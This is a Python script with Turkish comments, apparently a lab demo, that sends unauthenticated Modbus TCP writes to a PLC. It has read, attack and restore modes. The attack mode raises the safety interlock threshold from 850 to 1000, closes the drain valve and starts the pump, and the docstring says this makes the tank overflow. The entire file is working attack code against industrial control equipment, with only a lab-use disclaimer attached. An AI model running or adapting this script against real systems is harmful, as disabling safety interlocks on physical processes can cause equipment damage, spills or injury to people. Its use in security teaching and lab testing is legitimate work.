#!/usr/bin/env python3
"""Saldırı demosu: yetkisiz Modbus TCP yazma ile PLC güvenlik kilidini devre dışı bırakma.

YALNIZ laboratuvar ortamında, kendi PLC'nize karşı kullanın.
Bağımlılık yok (yalnız standart kütüphane) -> Kali'de doğrudan çalışır.

  python3 modbus-saldiri.py 10.10.70.10 oku      # keşif: seviye, sınır, bobinler
  python3 modbus-saldiri.py 10.10.70.10 saldir   # sınırı 1000 yap, pompayı aç -> tank taşar
  python3 modbus-saldiri.py 10.10.70.10 onar     # sınır 850, pompa kapalı, vana açık

Bağlantı kurulamazsa (segmentli ağ) bunu açıkça yazar ve 2 ile çıkar.
"""
import socket
import struct
import sys

_tid = 0


def istek(s, fonk, veri):
    global _tid
    _tid += 1
    pdu = bytes([fonk]) + veri
    s.sendall(struct.pack(">HHHB", _tid, 0, len(pdu) + 1, 1) + pdu)
    bas = s.recv(7)
    _, _, uzunluk, _ = struct.unpack(">HHHB", bas)
    yanit = s.recv(uzunluk - 1)
    if yanit[0] & 0x80:
        raise RuntimeError(f"Modbus hata kodu {yanit[1]}")
    return yanit


def oku(s):
    hr = istek(s, 3, struct.pack(">HH", 0, 2))
    seviye, sinir = struct.unpack(">HH", hr[2:6])
    bit = istek(s, 1, struct.pack(">HH", 0, 4))[2]
    durum = {ad: bool(bit >> i & 1) for i, ad in enumerate(("pompa", "vana", "alarm", "tasma"))}
    print(f"seviye={seviye} ust_sinir={sinir} " + " ".join(f"{k}={int(v)}" for k, v in durum.items()))


def yaz_kayit(s, adres, deger):
    istek(s, 6, struct.pack(">HH", adres, deger))


def yaz_bobin(s, adres, acik):
    istek(s, 5, struct.pack(">HH", adres, 0xFF00 if acik else 0))


def main():
    if len(sys.argv) != 3 or sys.argv[2] not in ("oku", "saldir", "onar"):
        sys.exit(__doc__)
    hedef, eylem = sys.argv[1], sys.argv[2]
    try:
        s = socket.create_connection((hedef, 502), timeout=5)
    except OSError as e:
        print(f"ENGELLENDI: {hedef}:502 bağlantısı kurulamadı ({e})")
        sys.exit(2)
    with s:
        oku(s)
        if eylem == "saldir":
            yaz_kayit(s, 1, 1000)   # güvenlik kilidi eşiği 850 -> 1000
            yaz_bobin(s, 1, False)  # boşaltma vanasını kapat
            yaz_bobin(s, 0, True)   # pompayı çalıştır
            print("YAZILDI: ust_sinir=1000, vana=0, pompa=1")
        elif eylem == "onar":
            yaz_bobin(s, 0, False)
            yaz_kayit(s, 1, 850)
            yaz_bobin(s, 1, True)
            print("ONARILDI: pompa=0, ust_sinir=850, vana=1")
        if eylem != "oku":
            oku(s)


if __name__ == "__main__":
    main()
